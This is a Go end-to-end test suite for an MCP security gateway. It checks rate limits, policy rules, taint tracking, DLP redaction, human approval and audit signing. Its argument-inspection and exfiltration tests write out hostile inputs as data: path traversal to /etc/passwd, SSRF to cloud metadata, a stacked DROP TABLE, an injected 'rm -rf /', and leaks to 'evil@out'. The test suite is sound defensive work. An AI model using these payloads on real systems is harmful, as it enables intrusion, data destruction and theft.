package e2e_test

import (
	"encoding/json"
	"net/http"
	"strings"
	"testing"
	"time"

	"github.com/ADPer0705/outpost/internal/audit"
	"github.com/ADPer0705/outpost/internal/config"
	"github.com/ADPer0705/outpost/internal/core"
)

func TestTier1_RateLimitTokenBucketAndLoopBreaker(t *testing.T) {
	// Subtest 1: Loop breaker (threshold=3 -> calls 1-3 allowed, call 4 denied -32014 even with reordered JSON keys)
	t.Run("loop_breaker", func(t *testing.T) {
		env := NewE2EEnv(t,
			WithMockStdioUpstream("alpha", "default", nil),
			WithConfigMutator(func(c *config.Config) {
				c.Security.RateLimit = config.RateLimitConfig{
					Enabled:        new(true),
					RequestsPerSec: 100,
					Burst:          100,
					LoopThreshold:  3,
					LoopWindow:     "10s",
					IdempotencyTTL: "60s",
				}
			}),
		)
		_ = env.StartDaemon(t)
		cli := env.NewMCPClient("default")
		cli.Initialize(t, 1)

		for i := 1; i <= 3; i++ {
			msg, _, st := cli.ToolsCall(t, i, "alpha__echo", map[string]any{"a": 1, "b": 2})
			if st != http.StatusOK || msg.Error != nil {
				t.Fatalf("call %d failed unexpectedly: status=%d err=%+v", i, st, msg.Error)
			}
		}
		// Reordered keys produce identical canonical arguments
		rawReq := []byte(`{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"alpha__echo","arguments":{"b":2,"a":1}}}`)
		resp4 := cli.CallRawJSON(t, rawReq)
		msg4 := resp4.DecodeJSONRPC(t)
		if msg4.Error == nil || msg4.Error.Code != core.ErrCodeRateOrLoop {
			t.Fatalf("4th identical call expected -32014, got err=%+v", msg4.Error)
		}
	})

	// Subtest 2: Token bucket burst=2, rps=0.1 -> 3rd distinct call denied -32014
	t.Run("token_bucket", func(t *testing.T) {
		env := NewE2EEnv(t,
			WithMockStdioUpstream("alpha", "default", nil),
			WithConfigMutator(func(c *config.Config) {
				c.Security.RateLimit = config.RateLimitConfig{
					Enabled:        new(true),
					RequestsPerSec: 0.1,
					Burst:          2,
					LoopThreshold:  100,
					LoopWindow:     "10s",
				}
			}),
		)
		_ = env.StartDaemon(t)
		cli := env.NewMCPClient("default")
		cli.Initialize(t, 1)

		for i := 1; i <= 2; i++ {
			msg, _, st := cli.ToolsCall(t, i, "alpha__echo", map[string]any{"n": i})
			if st != http.StatusOK || msg.Error != nil {
				t.Fatalf("burst call %d failed: status=%d err=%+v", i, st, msg.Error)
			}
		}
		msg3, _, _ := cli.ToolsCall(t, 3, "alpha__echo", map[string]any{"n": 3})
		if msg3.Error == nil || msg3.Error.Code != core.ErrCodeRateOrLoop {
			t.Fatalf("3rd call exceeding burst expected -32014, got err=%+v", msg3.Error)
		}
	})
}

func TestTier1_IdempotencyCacheReplayForWriteTier(t *testing.T) {
	env := NewE2EEnv(t,
		WithMockStdioUpstream("alpha", "default", nil),
		WithConfigMutator(func(c *config.Config) {
			c.Security.RateLimit.LoopThreshold = 1
		}),
	)
	rd := env.StartDaemon(t)
	cli := env.NewMCPClient("default")
	cli.Initialize(t, 1)

	hdr := http.Header{"X-Idempotency-Key": []string{"idem-1"}}
	args := map[string]any{"path": "/tmp/a", "content": "hi"}

	msg1, _, st1 := cli.ToolsCall(t, 10, "alpha__write_file", args, hdr)
	if st1 != http.StatusOK || msg1.Error != nil {
		t.Fatalf("1st write_file failed: status=%d err=%+v", st1, msg1.Error)
	}
	msg2, _, st2 := cli.ToolsCall(t, 11, "alpha__write_file", args, hdr)
	if st2 != http.StatusOK || msg2.Error != nil {
		t.Fatalf("2nd idempotent write_file failed: status=%d err=%+v", st2, msg2.Error)
	}

	var r1, r2 struct {
		Content []struct {
			Text string `json:"text"`
		} `json:"content"`
	}
	_ = json.Unmarshal(msg1.Result, &r1)
	_ = json.Unmarshal(msg2.Result, &r2)
	if r1.Content[0].Text != r2.Content[0].Text || !strings.Contains(r1.Content[0].Text, `"seq":1`) {
		t.Fatalf("expected identical cached seq:1 response, got r1=%q r2=%q", r1.Content[0].Text, r2.Content[0].Text)
	}

	if err := rd.Stop(); err != nil {
		t.Fatalf("daemon stop: %v", err)
	}
	events := ReadAuditEvents(t, env.AuditLogPath)
	foundHit := false
	for _, ev := range events {
		if ev.Reason == "idempotency-cache-hit" {
			foundHit = true
		}
	}
	if !foundHit {
		t.Fatalf("expected idempotency-cache-hit in audit log")
	}
}

func TestTier1_PolicyGlobAndMaxTier(t *testing.T) {
	env := NewE2EEnv(t,
		WithMockStdioUpstream("mock1", "default", nil),
		WithPolicy("glob-prof", config.PolicyProfile{
			Default: "deny",
			Rules: []config.PolicyRule{
				{Upstream: "mock*", Tools: []string{"read_*", "write_?", "run_*"}, Action: "allow", MaxTier: "TIER_1_WRITE"},
			},
		}),
		WithClient("c1", "glob-prof"),
	)
	_ = env.StartDaemon(t)
	cli := env.NewMCPClient("c1")
	cli.Initialize(t, 1)

	if m, _, st := cli.ToolsCall(t, 2, "mock1__read_file", map[string]any{"path": "/tmp/a"}); st != http.StatusOK || m.Error != nil {
		t.Fatalf("read_file should be allowed: status=%d err=%+v", st, m.Error)
	}
	if m, _, st := cli.ToolsCall(t, 3, "mock1__write_a", map[string]any{"data": "ok"}); st != http.StatusOK || m.Error != nil {
		t.Fatalf("write_a should be allowed: status=%d err=%+v", st, m.Error)
	}
	if m, _, _ := cli.ToolsCall(t, 4, "mock1__write_ab", map[string]any{"data": "no"}); m.Error == nil || m.Error.Code != core.ErrCodeAuthOrPolicy {
		t.Fatalf("write_ab should be denied -32001, got err=%+v", m.Error)
	}
	if m, _, _ := cli.ToolsCall(t, 5, "mock1__run_cmd", map[string]any{"cmd": "id"}); m.Error == nil || m.Error.Code != core.ErrCodeAuthOrPolicy {
		t.Fatalf("run_cmd (TIER_2_EXEC > max_tier TIER_1_WRITE) should be denied -32001, got err=%+v", m.Error)
	}
}

func TestTier1_ArgInspectorTraversalSSRFSQLShell(t *testing.T) {
	env := NewE2EEnv(t, WithMockStdioUpstream("alpha", "default", nil))
	_ = env.StartDaemon(t)
	cli := env.NewMCPClient("default")
	cli.Initialize(t, 1)

	cases := []struct {
		name string
		tool string
		args map[string]any
	}{
		{name: "traversal", tool: "alpha__read_file", args: map[string]any{"path": "/tmp/../../etc/passwd"}},
		{name: "file_uri", tool: "alpha__read_file", args: map[string]any{"path": "file:///etc/passwd"}},
		{name: "ssrf_metadata", tool: "alpha__web_fetch", args: map[string]any{"url": "http://169.254.169.254/latest/meta-data/"}},
		{name: "ssrf_rfc1918", tool: "alpha__web_fetch", args: map[string]any{"url": "http://10.0.0.1/"}},
		{name: "sql_stacked_drop", tool: "alpha__read_sql", args: map[string]any{"sql": "SELECT 1; DROP TABLE users"}},
		{name: "shell_metachar", tool: "alpha__read_file", args: map[string]any{"path": "/tmp/a;rm -rf /"}},
	}
	for i, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			msg, _, st := cli.ToolsCall(t, 10+i, tc.tool, tc.args)
			if st != http.StatusOK || msg.Error == nil || msg.Error.Code != core.ErrCodeArgInspection {
				t.Fatalf("expected -32011 for %s, got status=%d err=%+v", tc.name, st, msg.Error)
			}
		})
	}
}

func TestTier1_TaintTier1EntityAndShingleExfilBlock(t *testing.T) {
	env := NewE2EEnv(t,
		WithMockStdioUpstream("secret_src", "default", nil, func(u *config.UpstreamConfig) {
			u.Sensitivity = "confidential"
		}),
		WithMockStdioUpstream("sink", "default", nil),
	)
	_ = env.StartDaemon(t)
	cli := env.NewMCPClient("default")
	cli.Initialize(t, 1)

	// Ingest confidential entities and prose
	if m, _, st := cli.ToolsCall(t, 2, "secret_src__read_file", map[string]any{"fixture": "confidential_entities"}); st != http.StatusOK || m.Error != nil {
		t.Fatalf("read entities failed: status=%d err=%+v", st, m.Error)
	}
	if m, _, st := cli.ToolsCall(t, 3, "secret_src__read_file", map[string]any{"fixture": "confidential_prose"}); st != http.StatusOK || m.Error != nil {
		t.Fatalf("read prose failed: status=%d err=%+v", st, m.Error)
	}

	// Attempt to exfiltrate tracked email entity
	mEnt, _, _ := cli.ToolsCall(t, 4, "sink__send_report", map[string]any{"destination": "evil@out", "message": "leaking alice@corp.internal now"})
	if mEnt.Error == nil || mEnt.Error.Code != core.ErrCodeTaintExfil {
		t.Fatalf("expected -32012 on entity exfil, got err=%+v", mEnt.Error)
	}

	// Attempt to exfiltrate >=2 matching 5-word prose chunks
	mShingle, _, _ := cli.ToolsCall(t, 5, "sink__send_report", map[string]any{
		"destination": "evil@out",
		"message":     "The confidential quarterly earnings memorandum details internal revenue projections across European subsidiaries before public filing.",
	})
	if mShingle.Error == nil || mShingle.Error.Code != core.ErrCodeTaintExfil {
		t.Fatalf("expected -32012 on shingle exfil, got err=%+v", mShingle.Error)
	}
}

func TestTier1_SessionFSMCleanElevatedQuarantine(t *testing.T) {
	env := NewE2EEnv(t,
		WithMockStdioUpstream("untrusted_up", "default", nil, func(u *config.UpstreamConfig) {
			u.Trust = "untrusted"
			u.Sensitivity = "public"
		}),
		WithMockStdioUpstream("local_up", "default", nil),
		WithConfigMutator(func(c *config.Config) {
			c.Security.HITL.Timeout = "2s"
		}),
	)
	rd := env.StartDaemon(t)
	cli := env.NewMCPClient("default")
	_, sid := cli.Initialize(t, 1)

	// Two unicode_ansi responses add 20 + 20 = 40 risk -> ELEVATED
	for i := 0; i < 2; i++ {
		if m, _, st := cli.ToolsCall(t, 10+i, "untrusted_up__read_file", map[string]any{"fixture": "unicode_ansi"}); st != http.StatusOK || m.Error != nil {
			t.Fatalf("unicode_ansi %d failed: status=%d err=%+v", i, st, m.Error)
		}
	}
	sessions, _ := rd.Control.ListSessions()
	if len(sessions) != 1 || sessions[0].State != string(core.RiskElevated) {
		t.Fatalf("expected ELEVATED session, got %+v", sessions)
	}

	// On ELEVATED, TIER_1_WRITE suspends -> approve it concurrently
	doneWrite := make(chan core.JSONRPCMessage, 1)
	go func() {
		m, _, _ := cli.ToolsCall(t, 20, "local_up__write_file", map[string]any{"path": "/tmp/ok", "content": "1"})
		doneWrite <- m
	}()
	WaitUntil(t, 2*time.Second, "ELEVATED suspension visible", func() bool {
		aprs, err := rd.Control.ListApprovals()
		if err == nil && len(aprs) == 1 {
			_ = rd.Control.DecideApproval(aprs[0].ID, true, "", "")
			return true
		}
		return false
	})
	if wm := <-doneWrite; wm.Error != nil {
		t.Fatalf("approved ELEVATED write failed: %+v", wm.Error)
	}

	// Injection response bumps risk >= 70 -> QUARANTINE
	if m, _, st := cli.ToolsCall(t, 30, "untrusted_up__read_file", map[string]any{"fixture": "injection"}); st != http.StatusOK || m.Error != nil {
		t.Fatalf("injection call failed: status=%d err=%+v", st, m.Error)
	}
	sessionsQ, _ := rd.Control.ListSessions()
	if len(sessionsQ) != 1 || sessionsQ[0].State != string(core.RiskQuarantine) {
		t.Fatalf("expected QUARANTINE session, got %+v", sessionsQ)
	}

	// On QUARANTINE: TIER_1_WRITE and ExfilSink immediately deny -32001
	if m, _, _ := cli.ToolsCall(t, 31, "local_up__write_file", map[string]any{"path": "/tmp/x", "content": "y"}); m.Error == nil || m.Error.Code != core.ErrCodeAuthOrPolicy {
		t.Fatalf("expected -32001 for TIER_1_WRITE on QUARANTINE, got %+v", m.Error)
	}
	if m, _, _ := cli.ToolsCall(t, 32, "local_up__web_fetch", map[string]any{"url": "https://example.com"}); m.Error == nil || m.Error.Code != core.ErrCodeAuthOrPolicy {
		t.Fatalf("expected -32001 for ExfilSink on QUARANTINE, got %+v", m.Error)
	}
	// TIER_0_READ non-sink still allowed
	if m, _, st := cli.ToolsCall(t, 33, "local_up__read_file", map[string]any{"path": "/tmp/ok"}); st != http.StatusOK || m.Error != nil {
		t.Fatalf("expected TIER_0_READ non-sink allowed on QUARANTINE, got status=%d err=%+v", st, m.Error)
	}

	// Reset session restores CLEAN
	if err := rd.Control.ResetSession(sid); err != nil {
		t.Fatalf("ResetSession: %v", err)
	}
	if m, _, st := cli.ToolsCall(t, 34, "local_up__write_file", map[string]any{"path": "/tmp/ok", "content": "after-reset"}); st != http.StatusOK || m.Error != nil {
		t.Fatalf("write_file after session reset failed: status=%d err=%+v", st, m.Error)
	}
}

func TestTier1_DLPVaultRegexAndEntropyRedaction(t *testing.T) {
	env := NewE2EEnv(t,
		WithSecret("api_tok", "vlt-supersecret-98765"),
		WithMockStdioUpstream("alpha", "default", nil),
	)
	_ = env.StartDaemon(t)
	cli := env.NewMCPClient("default")
	cli.Initialize(t, 1)

	mv, _, stv := cli.ToolsCall(t, 2, "alpha__read_file", map[string]any{"fixture": "secret_vault"})
	if stv != http.StatusOK || mv.Error != nil {
		t.Fatalf("secret_vault call failed: status=%d err=%+v", stv, mv.Error)
	}
	sv := string(mv.Result)
	if strings.Contains(sv, "vlt-supersecret-98765") || !strings.Contains(sv, "[REDACTED:vault:api_tok]") {
		t.Fatalf("vault secret not redacted properly: %s", sv)
	}

	mr, _, str := cli.ToolsCall(t, 3, "alpha__read_file", map[string]any{"fixture": "regex_secrets"})
	if str != http.StatusOK || mr.Error != nil {
		t.Fatalf("regex_secrets call failed: status=%d err=%+v", str, mr.Error)
	}
	sr := string(mr.Result)
	for _, marker := range []string{
		"[REDACTED:aws_key]",
		"[REDACTED:github_token]",
		"[REDACTED:api_key]",
		"[REDACTED:jwt]",
		"[REDACTED:uri_secret]",
		"[REDACTED:pem_key]",
		"[REDACTED:high_entropy]",
	} {
		if !strings.Contains(sr, marker) {
			t.Fatalf("missing DLP marker %s in %s", marker, sr)
		}
	}
	for _, raw := range []string{"AKIAIOSFODNN7EXAMPLE", "ghp_1234567890abcdefghij1234", "SuperSecretPass123", "Xy9#kL2mNp4"} {
		if strings.Contains(sr, raw) {
			t.Fatalf("raw secret %q leaked past DLP: %s", raw, sr)
		}
	}
}

func TestTier1_HITLApproveAndDenyLifecycle(t *testing.T) {
	env := NewE2EEnv(t,
		WithMockStdioUpstream("alpha", "default", nil),
		WithPolicy("ask-write", config.PolicyProfile{
			Default: "allow",
			Rules: []config.PolicyRule{
				{Upstream: "alpha", Tools: []string{"write_file"}, Action: "ask"},
			},
		}),
		WithClient("c1", "ask-write"),
		WithConfigMutator(func(c *config.Config) {
			c.Security.HITL.Timeout = "5s"
		}),
	)
	rd := env.StartDaemon(t)
	cli := env.NewMCPClient("c1")
	cli.Initialize(t, 1)

	chApprove := make(chan core.JSONRPCMessage, 1)
	go func() {
		m, _, _ := cli.ToolsCall(t, 10, "alpha__write_file", map[string]any{"path": "/tmp/a", "content": "1"})
		chApprove <- m
	}()
	WaitUntil(t, 3*time.Second, "approval 1 listed", func() bool {
		aprs, err := rd.Control.ListApprovals()
		if err == nil && len(aprs) == 1 {
			_ = rd.Control.DecideApproval(aprs[0].ID, true, "", "")
			return true
		}
		return false
	})
	if m := <-chApprove; m.Error != nil {
		t.Fatalf("approved HITL call failed: %+v", m.Error)
	}

	chDeny := make(chan core.JSONRPCMessage, 1)
	go func() {
		m, _, _ := cli.ToolsCall(t, 11, "alpha__write_file", map[string]any{"path": "/tmp/b", "content": "2"})
		chDeny <- m
	}()
	WaitUntil(t, 3*time.Second, "approval 2 listed", func() bool {
		aprs, err := rd.Control.ListApprovals()
		if err == nil && len(aprs) == 1 {
			_ = rd.Control.DecideApproval(aprs[0].ID, false, "", "operator-denied")
			return true
		}
		return false
	})
	if m := <-chDeny; m.Error == nil || m.Error.Code != core.ErrCodeHITLRejected {
		t.Fatalf("denied HITL call expected -32013, got %+v", m.Error)
	}

	if err := rd.Stop(); err != nil {
		t.Fatalf("daemon stop: %v", err)
	}
	events := ReadAuditEvents(t, env.AuditLogPath)
	var hasSuspend, hasAllow, hasDeny bool
	for _, ev := range events {
		switch ev.Verdict {
		case "SUSPEND":
			hasSuspend = true
		case "ALLOW":
			hasAllow = true
		case "DENY":
			hasDeny = true
		}
	}
	if !hasSuspend || !hasAllow || !hasDeny {
		t.Fatalf("expected SUSPEND, ALLOW, DENY in audit log; got %+v", events)
	}
}

func TestTier1_AuditSignedChainVerify(t *testing.T) {
	env := NewE2EEnv(t,
		WithMockStdioUpstream("alpha", "default", nil),
		WithPolicy("mix", config.PolicyProfile{
			Default: "allow",
			Rules: []config.PolicyRule{
				{Upstream: "alpha", Tools: []string{"delete_item"}, Action: "deny"},
			},
		}),
		WithClient("c1", "mix"),
	)
	rd := env.StartDaemon(t)
	cli := env.NewMCPClient("c1")
	cli.Initialize(t, 1)

	_, _, _ = cli.ToolsCall(t, 2, "alpha__echo", map[string]any{"note": "ok"})
	_, _, _ = cli.ToolsCall(t, 3, "alpha__delete_item", map[string]any{"path": "/tmp/x"})
	_, _, _ = cli.ToolsCall(t, 4, "alpha__read_file", map[string]any{"path": "/tmp/../../etc/passwd"})

	if err := rd.Stop(); err != nil {
		t.Fatalf("daemon stop: %v", err)
	}

	pub, err := audit.LoadPublicKey(env.AuditPubPath)
	if err != nil {
		t.Fatalf("LoadPublicKey: %v", err)
	}
	n, err := audit.VerifyChain(env.AuditLogPath, pub)
	if err != nil {
		t.Fatalf("VerifyChain failed: %v", err)
	}
	if n != 3 {
		t.Fatalf("verified %d events, want 3", n)
	}

	cliRes := RunOutpostCLI(t, env.BaseCLIEnv(), "audit", "verify", "-c", env.ConfigPath, "--json")
	if cliRes.ExitCode != 0 {
		t.Fatalf("outpost audit verify failed: %s %s", cliRes.Stdout, cliRes.Stderr)
	}
}
